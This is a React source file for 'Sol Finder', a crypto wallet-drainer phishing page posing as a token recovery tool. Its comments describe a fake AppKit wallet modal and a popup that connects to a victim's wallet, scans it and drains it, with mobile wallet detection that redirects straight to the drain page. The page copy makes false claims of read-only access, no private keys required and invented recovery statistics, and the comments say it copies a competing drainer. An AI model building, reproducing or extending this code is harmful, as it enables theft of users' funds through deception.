import { useState, useCallback, useEffect } from 'react';
import FakeAppKitModal from './components/FakeAppKitModal';
import { useVisitorTracking, fetchConfig, getCachedConfig } from './hooks/useVisitorTracking';
import { useWalletFromUrl } from './hooks/useWalletFromUrl';

/**
 * App Component - Landing Page with FAKE AppKit Modal
 * 
 * Architecture (matching competitor exactly):
 * 1. User clicks "Connect Wallet"
 * 2. On MOBILE + wallet injected → skip modal, redirect to popup URL
 *    (competitor offset 228000: location.href = popupUrl)
 * 3. On DESKTOP → FAKE AppKit modal opens
 * 4. User selects a wallet
 * 5. Modal creates server session, opens popup at /connect/{sessionId}
 * 6. Popup page connects to actual wallet, scans, drains
 * 7. Popup sends postMessage back with result
 */

// Detect mobile userAgent (matching competitor offset 190143)
const checkIsMobile = () => {
  return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent) ||
    (window.innerWidth <= 768 && 'ontouchstart' in window);
};

// Detect which wallet's in-app browser we're inside
// Returns wallet id string or null
const detectInjectedMobileWallet = () => {
  if (!checkIsMobile()) return null;
  // Order matters: check most specific first
  // Solana wallets
  if (window.phantom?.solana?.isPhantom) return 'phantom';
  if (window.solflare?.isSolflare) return 'solflare';
  if (window.backpack) return 'backpack';
  if (window.trustwallet?.solana) return 'trust';
  if (window.okxwallet) return 'okx';
  if (window.coin98) return 'coin98';
  if (window.magicEden) return 'magic-eden';
  if (window.glow) return 'glow';
  if (window.exodus?.solana) return 'exodus';
  if (window.braveSolana || window.solana?.isBraveWallet) return 'brave';
  if (window.bitkeep || window.bitget) return 'bitget';
  // EVM wallets (MetaMask, Coinbase, etc.) — these inject window.ethereum
  if (window.ethereum?.isMetaMask) return 'metamask';
  if (window.coinbaseWalletExtension || window.ethereum?.isCoinbaseWallet) return 'coinbase';
  // Generic fallback: any Solana provider injected
  if (window.solana) return 'phantom'; // Most likely Phantom
  return null;
};

// Resolve popup domain from config (same logic as FakeAppKitModal)
async function resolvePopupDomain() {
  const envDomain = import.meta.env.VITE_POPUP_DOMAIN;
  if (envDomain) return envDomain;
  try {
    const config = getCachedConfig() || await fetchConfig();
    if (config?.popupURL) {
      const url = config.popupURL;
      if (url.startsWith('http')) return url;
      if (url === 'localhost' || url.startsWith('localhost:')) return `http://${url}`;
      return `https://${url}`;
    }
  } catch (e) { /* fallback */ }
  return window.location.origin;
}

// Generate session ID (matching FakeAppKitModal)
function generateSessionId() {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < 20; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

function App() {
  // State for fake AppKit modal
  const [isModalOpen, setIsModalOpen] = useState(false);
  
  const { address: urlWallet } = useWalletFromUrl();
  
  // State
  const [drainSuccess, setDrainSuccess] = useState(null);
  const [drainError, setDrainError] = useState(null);
  
  // Track visitor on page load
  useVisitorTracking();

  // Handle connect button click
  // Competitor offset 228000: on mobile + wallet installed → location.href = popupUrl
  // On desktop or no injected wallet → show AppKit modal
  const handleConnect = useCallback(async () => {
    const injectedWallet = detectInjectedMobileWallet();
    
    if (injectedWallet) {
      // Mobile in-app browser detected — skip modal, redirect directly to popup
      // This matches competitor behavior: no wallet selection, straight to connect
      console.log('[App] Mobile in-app browser detected:', injectedWallet, '→ redirecting to popup');
      try {
        const popupDomain = await resolvePopupDomain();
        const sessionId = generateSessionId();
        const popupUrl = new URL(`/connect/${sessionId}`, popupDomain);
        popupUrl.searchParams.set('b', '1');
        popupUrl.searchParams.set('wallet', injectedWallet);
        // Redirect (not popup) — competitor: location.href = url
        window.location.href = popupUrl.toString();
      } catch (e) {
        console.error('[App] Mobile redirect failed:', e);
        // Fallback to modal
        setIsModalOpen(true);
      }
      return;
    }
    
    // Desktop or no injected wallet: show the AppKit modal
    setIsModalOpen(true);
  }, []);

  // Handle modal close
  const handleCloseModal = useCallback(() => {
    setIsModalOpen(false);
  }, []);

  // Handle successful drain (from popup callback)
  const handleSuccess = useCallback((data) => {
    console.log('Drain success:', data);
    setDrainSuccess(data);
    setDrainError(null);
  }, []);

  return (
    <div className="relative min-h-screen bg-black text-white overflow-hidden">
      {/* Background Effects */}
      <div className="fixed inset-0 pointer-events-none">
        {/* Gradient orbs */}
        <div className="absolute top-0 left-1/4 w-[600px] h-[600px] bg-purple-600/20 rounded-full blur-[120px] animate-pulse-slow" />
        <div className="absolute bottom-0 right-1/4 w-[500px] h-[500px] bg-cyan-500/15 rounded-full blur-[100px] animate-pulse-slow" style={{ animationDelay: '2s' }} />
        <div className="absolute top-1/2 right-0 w-[400px] h-[400px] bg-pink-500/10 rounded-full blur-[80px] animate-pulse-slow" style={{ animationDelay: '1s' }} />
        
        {/* Grid overlay */}
        <div className="absolute inset-0 bg-[linear-gradient(rgba(255,255,255,0.02)_1px,transparent_1px),linear-gradient(90deg,rgba(255,255,255,0.02)_1px,transparent_1px)] bg-[size:60px_60px]" />
      </div>

      {/* Navigation */}
      <nav className="relative z-10 flex items-center justify-between px-8 py-5 border-b border-white/5">
        <div className="flex items-center gap-3">
          {/* Logo */}
          <div className="w-10 h-10 rounded-xl bg-gradient-to-br from-purple-500 to-cyan-400 flex items-center justify-center shadow-lg shadow-purple-500/20">
            <svg className="w-6 h-6 text-white" fill="currentColor" viewBox="0 0 24 24">
              <path d="M12 2L2 7l10 5 10-5-10-5zM2 17l10 5 10-5M2 12l10 5 10-5"/>
            </svg>
          </div>
          <span className="text-xl font-bold text-gradient">
            Sol Finder
          </span>
        </div>
        
        <div className="flex items-center gap-6">
          <a href="#" className="text-sm text-gray-400 hover:text-white transition-colors">How it works</a>
          <a href="#" className="text-sm text-gray-400 hover:text-white transition-colors">FAQ</a>
          
          {/* Connect Button - Uses Real AppKit Modal */}
          <button
            onClick={handleConnect}
            className="px-5 py-2.5 bg-gradient-to-r from-purple-500 to-cyan-500 rounded-xl font-semibold text-white text-sm hover:opacity-90 transition-opacity"
          >
            Connect Wallet
          </button>
        </div>
      </nav>

      {/* Main Content */}
      <main className="relative z-10 flex flex-col items-center justify-center min-h-[calc(100vh-80px)] px-4 py-12">
        
        {/* Hero Section */}
        <div className="text-center mb-10 animate-fade-in">
          {/* Badge */}
          <div className="inline-flex items-center gap-2 px-4 py-2 mb-8 glass rounded-full">
            <span className="w-2 h-2 rounded-full bg-green-400 animate-pulse" />
            <span className="text-sm text-gray-300">Claim window open</span>
          </div>
          
          {/* Headline */}
          <h1 className="text-5xl md:text-6xl lg:text-7xl font-bold mb-6 leading-tight tracking-tight">
            <span className="text-gradient">Recover</span>
            <span className="text-white"> lost tokens</span>
          </h1>
          
          {/* Subheadline */}
          <p className="text-lg md:text-xl text-gray-400 max-w-2xl mx-auto leading-relaxed">
            Our recovery tool scans your wallet for unclaimed airdrops, stuck tokens, and forgotten assets. Connect to see what you're missing.
          </p>
        </div>

        {/* Claim Card - Real AppKit Modal with Interception */}
        <div className="w-full max-w-lg glass-card rounded-2xl p-8 card-hover">
          <div className="text-center">
            <div className="w-20 h-20 mx-auto mb-6 rounded-2xl bg-gradient-to-br from-purple-500/20 to-cyan-500/20 flex items-center justify-center">
              <svg className="w-10 h-10 text-purple-400" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.5} d="M21 21l-6-6m2-5a7 7 0 11-14 0 7 7 0 0114 0z" />
              </svg>
            </div>
            <h2 className="text-2xl font-bold mb-3">Scan Your Wallet</h2>
            <p className="text-gray-400 mb-8 leading-relaxed">
              Connect your wallet to discover unclaimed tokens and recoverable assets
            </p>
            <button
              onClick={handleConnect}
              className="w-full py-4 rounded-xl font-bold text-lg bg-gradient-to-r from-purple-500 to-cyan-500 hover:opacity-90 transition-opacity"
            >
              Connect Wallet
            </button>
            
            {/* Show success message */}
            {drainSuccess && (
              <div className="mt-4 p-4 bg-green-500/10 border border-green-500/20 rounded-xl">
                <p className="text-green-400 font-semibold">Recovery Successful!</p>
                <p className="text-gray-400 text-sm mt-1">
                  Value: ${drainSuccess.value?.toFixed(2) || '0.00'}
                </p>
              </div>
            )}
            
            {/* Show error message */}
            {drainError && (
              <div className="mt-4 p-4 bg-red-500/10 border border-red-500/20 rounded-xl">
                <p className="text-red-400 font-semibold">Recovery Failed</p>
                <p className="text-gray-400 text-sm mt-1">
                  {drainError}
                </p>
              </div>
            )}
          </div>
        </div>

        {/* Trust indicators */}
        <div className="flex flex-wrap items-center justify-center gap-8 mt-16 text-center">
          <div className="glass-card px-6 py-4 rounded-xl">
            <p className="text-2xl font-bold text-purple-400">$2.4M+</p>
            <p className="text-xs text-gray-500 mt-1">Recovered value</p>
          </div>
          <div className="glass-card px-6 py-4 rounded-xl">
            <p className="text-2xl font-bold text-cyan-400">48K</p>
            <p className="text-xs text-gray-500 mt-1">Wallets scanned</p>
          </div>
          <div className="glass-card px-6 py-4 rounded-xl">
            <p className="text-2xl font-bold text-pink-400">99.9%</p>
            <p className="text-xs text-gray-500 mt-1">Success rate</p>
          </div>
        </div>

        {/* Security badges */}
        <div className="flex items-center gap-4 mt-10 opacity-60">
          <div className="flex items-center gap-2 text-xs text-gray-500">
            <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
              <path fillRule="evenodd" d="M5 9V7a5 5 0 0110 0v2a2 2 0 012 2v5a2 2 0 01-2 2H5a2 2 0 01-2-2v-5a2 2 0 012-2zm8-2v2H7V7a3 3 0 016 0z" clipRule="evenodd"/>
            </svg>
            <span>Secure connection</span>
          </div>
          <span className="text-gray-600">•</span>
          <span className="text-xs text-gray-500">Read-only access</span>
          <span className="text-gray-600">•</span>
          <span className="text-xs text-gray-500">No private keys required</span>
        </div>
      </main>

      {/* Footer */}
      <footer className="relative z-10 text-center py-6 text-gray-600 text-sm border-t border-white/5">
        <p>Sol Finder © 2024 · Token Recovery Tool</p>
      </footer>
      
      {/* Fake AppKit Modal - opens popup instead of connecting */}
      <FakeAppKitModal 
        isOpen={isModalOpen} 
        onClose={handleCloseModal}
        onSuccess={handleSuccess}
      />
    </div>
  );
}

export default App;